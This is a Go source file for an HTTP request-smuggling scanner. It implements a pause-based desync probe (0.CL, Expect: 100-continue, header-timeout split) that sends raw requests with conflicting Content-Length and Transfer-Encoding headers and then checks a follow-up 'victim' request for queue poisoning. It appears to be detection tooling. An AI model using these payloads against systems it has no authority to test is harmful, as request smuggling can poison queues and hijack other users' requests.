package probe

import (
	"context"
	"fmt"
	"io"
	"net"
	"strings"
	"time"

	"github.com/skyrimdlyalohov-droid/omnislash/obfuscation"
)

// PauseMode selects the pause-based desync family.
type PauseMode string

const (
	// Pause0CL sends declared Content-Length but pauses before completing the
	// body (0.CL / timeout split): a front-end that times out waiting for body
	// may forward/close while the backend keeps parsing, poisoning the queue.
	Pause0CL PauseMode = "0cl"
	// PauseExpect100 sends Expect: 100-continue with ambiguous framing and
	// observes whether front-end/backend disagree on the 100/body boundary.
	PauseExpect100 PauseMode = "expect100"
	// PauseHeaderTimeout splits between headers and body by a calibrated pause.
	PauseHeaderTimeout PauseMode = "header-timeout"
)

// PauseDesyncProbe is a pause-based H1 desync probe (0.CL / Expect:100 /
// header-body timeout split). It uses the shared transport split writer
// (SplitRecordWriter, TCP_NODELAY) and calibrates pause duration from Koopman
// DMD over measured TTFB samples (or explicit Hold). Timing shifts are
// classified by the shared stats stack (Hodges-Lehmann + W2 decomposition +
// anytime-valid CS + optional TDA) to filter proxy jitter.
type PauseDesyncProbe struct {
	Mode PauseMode

	Method string
	Path   string

	// Hold is an explicit pause. Zero means "calibrate from Koopman/RTT".
	Hold time.Duration
	// Samples is the number of clean TTFB samples for calibration/baseline.
	Samples int
	// Pairs is the number of paired baseline/probe observations for the oracle.
	Pairs int
	// Attempts bounds repetitions (default 1).
	Attempts int

	Timeout      time.Duration
	Idle         time.Duration
	MaxHeader    int64
	MaxBody      int64
	JitterMaxIQR time.Duration
	RobustAlpha  float64
	// AnomalyShiftMS is the minimum timing shift (ms) treated as anomalous.
	AnomalyShiftMS float64

	SuccessContains string

	// Optional CEGIS/grammar mutation inputs (shared generator hook).
	TechStack []string
	Mutations []string
}

func (p *PauseDesyncProbe) Name() string {
	m := p.Mode
	if m == "" {
		m = Pause0CL
	}
	return "desync-pause/" + string(m)
}

func (p *PauseDesyncProbe) Execute(ctx context.Context, target Target, conn net.Conn) (*Result, error) {
	return nil, fmt.Errorf("%w: use ExecuteMulti", ErrMultiConn)
}

func (p *PauseDesyncProbe) mode() PauseMode {
	if p.Mode == "" {
		return Pause0CL
	}
	return p.Mode
}

func (p *PauseDesyncProbe) samples() int {
	if p.Samples > 0 {
		return p.Samples
	}
	if p.Pairs > 0 {
		return p.Pairs
	}
	return 5
}

func (p *PauseDesyncProbe) attempts() int {
	if p.Attempts > 0 {
		return p.Attempts
	}
	return 1
}

func (p *PauseDesyncProbe) hold() time.Duration {
	if p.Hold > 0 {
		return p.Hold
	}
	return 0
}

func (p *PauseDesyncProbe) timeout() time.Duration { return orDuration(p.Timeout, 10*time.Second) }
func (p *PauseDesyncProbe) idle() time.Duration    { return orDuration(p.Idle, 1500*time.Millisecond) }

func (p *PauseDesyncProbe) robustAlpha() float64 {
	if p.RobustAlpha > 0 && p.RobustAlpha < 1 {
		return p.RobustAlpha
	}
	return 0.05
}

// ExecuteMulti runs the pause-desync probe over pinned connections from source.
// It never dials directly and never uses net/http.
func (p *PauseDesyncProbe) ExecuteMulti(ctx context.Context, target Target, source ConnSource) (*Result, error) {
	if target.Addr == "" {
		return nil, fmt.Errorf("probe: target address is required")
	}
	if source == nil {
		return nil, fmt.Errorf("probe: conn source is required")
	}
	mode := p.mode()
	timeout := p.timeout()
	idle := p.idle()
	attempts := p.attempts()

	// Attribution seed connection (closed immediately; real work uses fresh conns).
	conn0, err := source.Dial(ctx)
	if err != nil {
		return nil, err
	}
	e := newExec(ctx, p.Name(), target, conn0, timeout, p.MaxHeader, orInt64(p.MaxBody, defaultMaxBody))
	_ = conn0.Close()

	// 1) Baseline clean TTFB samples (same pinned session/source) for jitter gate
	// and Koopman calibration. Uses existing readTTFB + clean request builder.
	cleanReq := buildCleanRequest(target)
	cleanTTFB := make([]float64, 0, p.samples())
	var baseline *Response
	for i := 0; i < p.samples(); i++ {
		if err := ctx.Err(); err != nil {
			return e.finish(), err
		}
		conn, derr := source.Dial(ctx)
		if derr != nil {
			e.addFinding(Finding{Kind: "dial_error", Confidence: ConfidenceLow, Detail: derr.Error()})
			continue
		}
		_ = setNoDelay(conn, true)
		ttfb, resp, rerr := readTTFB(ctx, conn, cleanReq, 0, timeout)
		_ = conn.Close()
		if resp != nil {
			resp.Seq = len(e.res.Responses) + 1
			e.res.Responses = append(e.res.Responses, *resp)
			if baseline == nil {
				baseline = resp
			}
		}
		if rerr != nil && resp == nil {
			continue
		}
		ms := float64(ttfb.Microseconds()) / 1000.0
		if ms > 0 {
			cleanTTFB = append(cleanTTFB, ms)
		}
		// Record the clean exchange as evidence (not a mutation).
		e.seq++
		e.res.addWrite(e.seq, cleanReq, time.Since(e.start), 0)
	}
	if len(cleanTTFB) == 0 {
		e.addFinding(Finding{Kind: "no_baseline", Confidence: ConfidenceLow, Detail: "no clean TTFB samples collected"})
		return e.finish(), nil
	}

	// Jitter gate (reuse existing robust spread / IQR logic via JitterGate).
	jg := JitterGate{Samples: 0, Threshold: p.JitterMaxIQR}
	// Feed gate with observed IQR manually by constructing from samples.
	iqr := durationFromMS(robustSpread(cleanTTFB))
	if iqr > jg.threshold() {
		e.addFinding(Finding{Kind: "jitter_gate_reject", Confidence: ConfidenceHigh,
			Detail: fmt.Sprintf("IQR %s > %s", iqr, jg.threshold())})
		e.res.Findings = append(e.res.Findings, Finding{Kind: "jitter_iqr", Confidence: ConfidenceLow,
			Detail: fmt.Sprintf("iqr=%s threshold=%s", iqr, jg.threshold())})
		return e.finish(), nil
	}
	e.res.Findings = append(e.res.Findings, Finding{Kind: "jitter_iqr", Confidence: ConfidenceLow,
		Detail: fmt.Sprintf("iqr=%s threshold=%s samples=%d", iqr, jg.threshold(), len(cleanTTFB))})

	// 2) Calibrate pause via Koopman DMD (existing) over TTFB series.
	pause, omega, calibrated := p.calibratePause(cleanTTFB)
	e.res.Burst = &Burst{Requests: 1, Mode: string(mode), HoldMS: float64(pause.Microseconds()) / 1000.0, Writes: 2}
	e.addFinding(Finding{Kind: "pause_calibrated", Confidence: ConfidenceLow,
		Detail: fmt.Sprintf("mode=%s pause=%s omega=%.6f calibrated=%v baseline_median_ms=%.3f", mode, pause, omega, calibrated, medianSorted(cleanTTFB))})

	// 3) Build carrier payload (optionally CEGIS-mutated headers/chunk extensions).
	carrier, splitAt, mutation, err := p.buildCarrier(target, mode)
	if err != nil {
		e.addFinding(Finding{Kind: "build_error", Confidence: ConfidenceLow, Detail: err.Error()})
		return e.finish(), nil
	}
	// CEGIS hook: compose grammar mutations when configured (common generator).
	if mutated, mname, ok := maybeCEGISMutate(carrier, p.Mutations, p.TechStack); ok {
		carrier = mutated
		if mutation == "" {
			mutation = mname
		} else {
			mutation = mutation + "+" + mname
		}
		// recompute split boundary conservatively: split at header terminator.
		if idx := strings.Index(string(carrier), "\r\n\r\n"); idx >= 0 {
			splitAt = idx + 4
		}
	}
	e.res.Mutation = mutation
	e.res.RawPair = &RawPair{Clean: string(cleanReq), Mutated: string(carrier), Minimal: string(carrier), Mutation: mutation}

	// 4) Paired observations: run pause-probe and compare timing/response to baseline.
	sigmaMS := float64(iqr.Microseconds()) / 1000.0
	noiseMS := maxFloat(sigmaMS, DefaultMinSigmaMS)
	cs := NewAnytimeValidCS(p.robustAlpha(), 1/(2*noiseMS), noiseMS)
	anomalyMS := p.AnomalyShiftMS
	if anomalyMS <= 0 {
		anomalyMS = 4 * noiseMS
	}
	cs.ConfigureStop(anomalyMS, 1.5*noiseMS)

	mutTTFB := make([]float64, 0, attempts*p.samples())
	cleanResiduals := make([]float64, 0, len(cleanTTFB))
	mutResiduals := make([]float64, 0, attempts*p.samples())
	for _, v := range cleanTTFB {
		cleanResiduals = append(cleanResiduals, v-medianSorted(cleanTTFB))
	}
	// Always publish baseline math context for JSONL/online-loop features.
	e.res.Math.CleanResiduals = append([]float64(nil), cleanResiduals...)
	e.res.Math.NoiseMS = noiseMS
	e.res.Math.SigmaMS = sigmaMS
	e.res.Math.Hold = pause

	var lastProbeResp, lastVictimResp *Response
	confirmed := false
	for attempt := 1; attempt <= attempts; attempt++ {
		if err := ctx.Err(); err != nil {
			return e.finish(), err
		}
		probeResp, victimResp, ttfbMS, probeErr := p.runOnce(ctx, source, e, target, carrier, splitAt, pause, timeout, idle)
		if probeResp != nil {
			lastProbeResp = probeResp
		}
		if victimResp != nil {
			lastVictimResp = victimResp
		}
		if ttfbMS > 0 {
			mutTTFB = append(mutTTFB, ttfbMS)
			resid := ttfbMS - medianSorted(cleanTTFB)
			mutResiduals = append(mutResiduals, resid)
			delta := ttfbMS - medianSorted(cleanTTFB)
			cs.Observe(delta)
		}
		if probeErr != nil && !isTimeout(probeErr) {
			e.addFinding(Finding{Kind: "probe_error", Confidence: ConfidenceLow, Detail: probeErr.Error()})
		}

		// Response-level desync evidence (reuse existing classification semantics).
		p.classifyResponses(e, mode, baseline, probeResp, victimResp)

		// Timing oracle (shared stats stack).
		if len(mutTTFB) >= minRobustPairs {
			shift := HodgesLehmannShift(cleanResiduals, mutResiduals)
			w2 := Wasserstein2Decompose(cleanResiduals, mutResiduals)
			stop, signal := cs.ShouldStop(minRobustPairs)
			e.res.Math.CleanResiduals = append([]float64(nil), cleanResiduals...)
			e.res.Math.MutResiduals = append([]float64(nil), mutResiduals...)
			e.res.Math.MutLatencies = append([]float64(nil), mutTTFB...)
			e.res.Math.NoiseMS = noiseMS
			e.res.Math.SigmaMS = sigmaMS
			e.res.Math.Hold = pause
			e.res.Math.CSObservations = cs.N
			e.res.Math.CSStopped = stop

			// Point-sampled TDA only when timing layer already signals.
			if (signal || mathAbs(shift) > anomalyMS) && len(mutTTFB) >= 4 {
				tda := ComputeTDA(mutTTFB, noiseMS)
				e.res.TDASummary = &tda
			}

			detail := fmt.Sprintf("hl_shift_ms=%.3f w2=%.4f loc=%.4f scale=%.4f shape=%.4f src=%s cs_stop=%v signal=%v", shift, w2.W2Sq, w2.LocationSq, w2.ScaleSq, w2.ShapeSq, w2.Source, stop, signal)
			if signal && w2.Source != "proxy_noise" {
				kind := "timeout_shift"
				if mode == PauseExpect100 {
					kind = "expect_timing_shift"
				}
				e.addFinding(Finding{Kind: kind, Confidence: ConfidenceMedium, Detail: detail, Score: clamp01(mathAbs(shift) / maxFloat(anomalyMS, 1))})
				e.res.TimingDivergence = kind
				confirmed = true
			} else if stop && !signal {
				e.addFinding(Finding{Kind: "timing_no_shift", Confidence: ConfidenceLow, Detail: detail})
			}
			if stop {
				break
			}
		}
	}

	// Strong response evidence upgrades confidence.
	if lastVictimResp != nil && p.SuccessContains != "" && containsMarker([]byte(lastVictimResp.Body), p.SuccessContains) {
		e.addFinding(Finding{Kind: "pause_desync_confirmed", Confidence: ConfidenceHigh,
			Detail: fmt.Sprintf("mode=%s victim carried marker %q", mode, p.SuccessContains), Response: lastVictimResp.Seq})
		e.res.ParserDivergence = string(ParserFEClosedBEWaiting)
		confirmed = true
	}
	if !confirmed && lastProbeResp == nil && lastVictimResp == nil {
		e.addFinding(Finding{Kind: "no_response", Confidence: ConfidenceLow, Detail: "no probe/victim response observed"})
	}
	if e.res.ParserDivergence == "" {
		if confirmed {
			e.res.ParserDivergence = string(ParserFEClosedBEWaiting)
		} else {
			e.res.ParserDivergence = string(ParserSyncOK)
		}
	}
	return e.finish(), nil
}

func (p *PauseDesyncProbe) calibratePause(cleanTTFBms []float64) (time.Duration, float64, bool) {
	if d := p.hold(); d > 0 {
		return d, 0, false
	}
	// Calibrate from Koopman DMD over the TTFB series (existing operator model).
	// Fallback: 3x median TTFB, clamped to [100ms, 3s].
	med := medianSorted(cleanTTFBms)
	fallback := time.Duration(med*3.0) * time.Millisecond
	if fallback < 100*time.Millisecond {
		fallback = 100 * time.Millisecond
	}
	if fallback > 3*time.Second {
		fallback = 3 * time.Second
	}
	fit, ok := FitBufferPhase(cleanTTFBms, time.Millisecond)
	if !ok {
		return fallback, 0, false
	}
	// AntiPhaseOffset is half-period; for a timeout-split we want at least one
	// full quiet window beyond the observed response rhythm, clamped.
	d := fit.AntiPhaseOffset() * 2
	if d < 100*time.Millisecond {
		d = 100 * time.Millisecond
	}
	if d > 3*time.Second {
		d = 3 * time.Second
	}
	// Never go below observed median (would not cross server read timeout).
	if d < time.Duration(med*2)*time.Millisecond {
		d = time.Duration(med*2) * time.Millisecond
	}
	if d > 3*time.Second {
		d = 3 * time.Second
	}
	return d, fit.DominantOmega, true
}

func (p *PauseDesyncProbe) buildCarrier(target Target, mode PauseMode) ([]byte, int, string, error) {
	method := strings.TrimSpace(p.Method)
	if method == "" {
		method = "POST"
	}
	path := target.RequestPath()
	if p.Path != "" {
		path = p.Path
	}
	host := target.HostHeader()
	nonce := newNonce()

	switch mode {
	case PauseExpect100:
		// Expect: 100-continue + ambiguous CL/TE. Split after headers.
		body := "0\r\n\r\n"
		raw := fmt.Sprintf("POST %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: omnislash-probe/1\r\nExpect: 100-continue\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\nConnection: keep-alive\r\nX-Omnislash-Probe: %s\r\n\r\n%s",
			path, host, nonce, body)
		splitAt := strings.Index(raw, "\r\n\r\n") + 4
		return []byte(raw), splitAt, "expect100+cl-te", nil

	case PauseHeaderTimeout:
		// Complete request but split between headers and body (pause before body).
		body := "x=1"
		raw := fmt.Sprintf("%s %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: omnislash-probe/1\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: %d\r\nConnection: keep-alive\r\nX-Omnislash-Probe: %s\r\n\r\n%s",
			method, path, host, len(body), nonce, body)
		splitAt := strings.Index(raw, "\r\n\r\n") + 4
		return []byte(raw), splitAt, "header-timeout", nil

	case Pause0CL:
		fallthrough
	default:
		// 0.CL / pause-based: declare CL for full body but send only partial body
		// before pause; the remaining bytes complete a smuggled-prefix shape.
		// We keep it conservative/read-only: smuggled victim marker is a GET line
		// in the body tail that only a desynced backend would interpret.
		smuggled := fmt.Sprintf("G")
		bodyFull := "0\r\n\r\n" + smuggled
		raw := fmt.Sprintf("%s %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: omnislash-probe/1\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: %d\r\nTransfer-Encoding: chunked\r\nConnection: keep-alive\r\nX-Omnislash-Probe: %s\r\n\r\n%s",
			method, path, host, len(bodyFull), nonce, bodyFull)
		// Split after the chunk terminator but before the smuggled byte.
		pivot := strings.Index(raw, "0\r\n\r\n")
		if pivot < 0 {
			return nil, 0, "", fmt.Errorf("probe: cannot locate 0.CL pivot")
		}
		splitAt := pivot + len("0\r\n\r\n")
		if splitAt <= 0 || splitAt >= len(raw) {
			// Fallback: split at header/body boundary.
			splitAt = strings.Index(raw, "\r\n\r\n") + 4
		}
		return []byte(raw), splitAt, "0cl+chunked", nil
	}
}

func (p *PauseDesyncProbe) runOnce(ctx context.Context, source ConnSource, e *exec, target Target, carrier []byte, splitAt int, pause, timeout, idle time.Duration) (*Response, *Response, float64, error) {
	// Probe connection: split write using shared SplitRecordWriter.
	conn, err := source.Dial(ctx)
	if err != nil {
		return nil, nil, 0, fmt.Errorf("probe: dial for pause: %w", err)
	}
	e.attach(conn)
	e.timeout = timeout

	rc := &recordingSplitConn{conn: conn, exec: e}
	sw := &obfuscation.SplitRecordWriter{
		Pivot:           obfuscation.NewDesyncPivot(splitAt),
		Delay:           pause,
		NoDelay:         true,
		MinSegmentBytes: 1, // pause-desync may split at small boundaries intentionally
	}
	start := time.Now()
	writeErr := sw.WriteTo(rc, carrier)
	ttfbMS := 0.0
	var probeResp *Response
	if writeErr != nil {
		_ = conn.Close()
		e.conn = nil
		return nil, nil, 0, fmt.Errorf("probe: split write: %w", writeErr)
	}
	resp, rerr := e.read()
	if resp != nil {
		probeResp = resp
		ttfbMS = float64(time.Since(start).Microseconds()) / 1000.0
	}
	if rerr != nil && !isTimeout(rerr) && resp == nil {
		_ = conn.Close()
		e.conn = nil
		return probeResp, nil, ttfbMS, rerr
	}
	// Drain late frames (e.g. 100 Continue + final response for Expect mode).
	extra := e.readUntilIdle(idle)
	if probeResp == nil && len(extra) > 0 {
		probeResp = extra[0]
		ttfbMS = float64(time.Since(start).Microseconds()) / 1000.0
	}
	_ = conn.Close()
	e.conn = nil

	// Victim/control request on a fresh connection from the same pinned source.
	vConn, err := source.Dial(ctx)
	if err != nil {
		return probeResp, nil, ttfbMS, fmt.Errorf("probe: dial for victim: %w", err)
	}
	e.attach(vConn)
	nonce := newNonce()
	canaryPath := target.RequestPath()
	if p.Path != "" {
		canaryPath = p.Path
	}
	victimReq := []byte(fmt.Sprintf("GET %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: omnislash-probe/1\r\nX-Omnislash-Probe: %s\r\nConnection: keep-alive\r\n\r\n",
		canaryPath, target.HostHeader(), nonce))
	if err := e.write(victimReq); err != nil {
		_ = vConn.Close()
		e.conn = nil
		return probeResp, nil, ttfbMS, fmt.Errorf("probe: victim write: %w", err)
	}
	after := e.readUntilIdle(idle)
	_ = vConn.Close()
	e.conn = nil
	var victimResp *Response
	if len(after) > 0 {
		victimResp = after[len(after)-1]
		// Extra responses = queue poison / desync evidence.
		if len(after) > 1 {
			e.addFinding(Finding{Kind: "extra_response", Confidence: ConfidenceHigh,
				Detail: fmt.Sprintf("%d responses for one victim request (pause desync queue poison)", len(after)), Response: after[0].Seq})
			e.res.ParserDivergence = string(ParserFEClosedBEWaiting)
		}
		// Look for prefix corruption.
		if baseline := baselineStatus(e.res.Responses); baseline != 0 && isCorruptionStatus(victimResp.Status) && victimResp.Status != baseline {
			e.addFinding(Finding{Kind: "prefix_corruption", Confidence: ConfidenceMedium,
				Detail: fmt.Sprintf("victim status %d differs from baseline %d after pause desync", victimResp.Status, baseline), Response: victimResp.Seq})
		}
		_ = nonce
	}
	return probeResp, victimResp, ttfbMS, nil
}

func (p *PauseDesyncProbe) classifyResponses(e *exec, mode PauseMode, baseline, probeResp, victimResp *Response) {
	if probeResp != nil {
		// 100 Continue observed for expect100 is useful evidence (not a vuln alone).
		if mode == PauseExpect100 && probeResp.Status == 100 {
			e.addFinding(Finding{Kind: "expect_100_observed", Confidence: ConfidenceLow,
				Detail: "server/proxy returned 100 Continue for Expect: 100-continue carrier", Response: probeResp.Seq})
		}
	}
	if baseline == nil || victimResp == nil {
		return
	}
	if victimResp.Status != baseline.Status && isCorruptionStatus(victimResp.Status) {
		e.addFinding(Finding{Kind: "queue_poison_timing", Confidence: ConfidenceMedium,
			Detail: fmt.Sprintf("victim status %d != baseline %d after pause mode %s", victimResp.Status, baseline.Status, mode), Response: victimResp.Seq})
		e.res.TimingDivergence = "queue_poison_timing"
	}
}

// baselineStatus returns the first response status seen (baseline) or 0.
func baselineStatus(responses []Response) int {
	if len(responses) == 0 {
		return 0
	}
	return responses[0].Status
}

// recordingSplitConn adapts SplitRecordWriter's conn.Write to exec.write so
// exchanges are recorded in Result (evidence) while preserving the shared
// split/NoDelay/delay transport behavior.
type recordingSplitConn struct {
	conn net.Conn
	exec *exec
}

func (c *recordingSplitConn) Read(_ []byte) (int, error) { return 0, io.EOF }
func (c *recordingSplitConn) Write(b []byte) (int, error) {
	if err := c.exec.write(b); err != nil {
		return 0, err
	}
	return len(b), nil
}
func (c *recordingSplitConn) Close() error                       { return c.conn.Close() }
func (c *recordingSplitConn) LocalAddr() net.Addr                { return c.conn.LocalAddr() }
func (c *recordingSplitConn) RemoteAddr() net.Addr               { return c.conn.RemoteAddr() }
func (c *recordingSplitConn) SetDeadline(t time.Time) error      { return c.conn.SetDeadline(t) }
func (c *recordingSplitConn) SetReadDeadline(t time.Time) error  { return c.conn.SetReadDeadline(t) }
func (c *recordingSplitConn) SetWriteDeadline(t time.Time) error { return c.conn.SetWriteDeadline(t) }
func (c *recordingSplitConn) SetNoDelay(noDelay bool) error {
	// Keep shared transport behavior (TCP_NODELAY) on the real socket.
	if nd, ok := c.conn.(interface{ SetNoDelay(bool) error }); ok {
		return nd.SetNoDelay(noDelay)
	}
	return setNoDelay(c.conn, noDelay)
}

func durationFromMS(ms float64) time.Duration {
	if ms <= 0 {
		return 0
	}
	return time.Duration(ms * float64(time.Millisecond))
}

func mathAbs(v float64) float64 {
	if v < 0 {
		return -v
	}
	return v
}

func clamp01(v float64) float64 {
	if v < 0 {
		return 0
	}
	if v > 1 {
		return 1
	}
	return v
}

func maxFloat(a, b float64) float64 {
	if a > b {
		return a
	}
	return b
}

var _ Probe = (*PauseDesyncProbe)(nil)
var _ MultiConnProbe = (*PauseDesyncProbe)(nil)
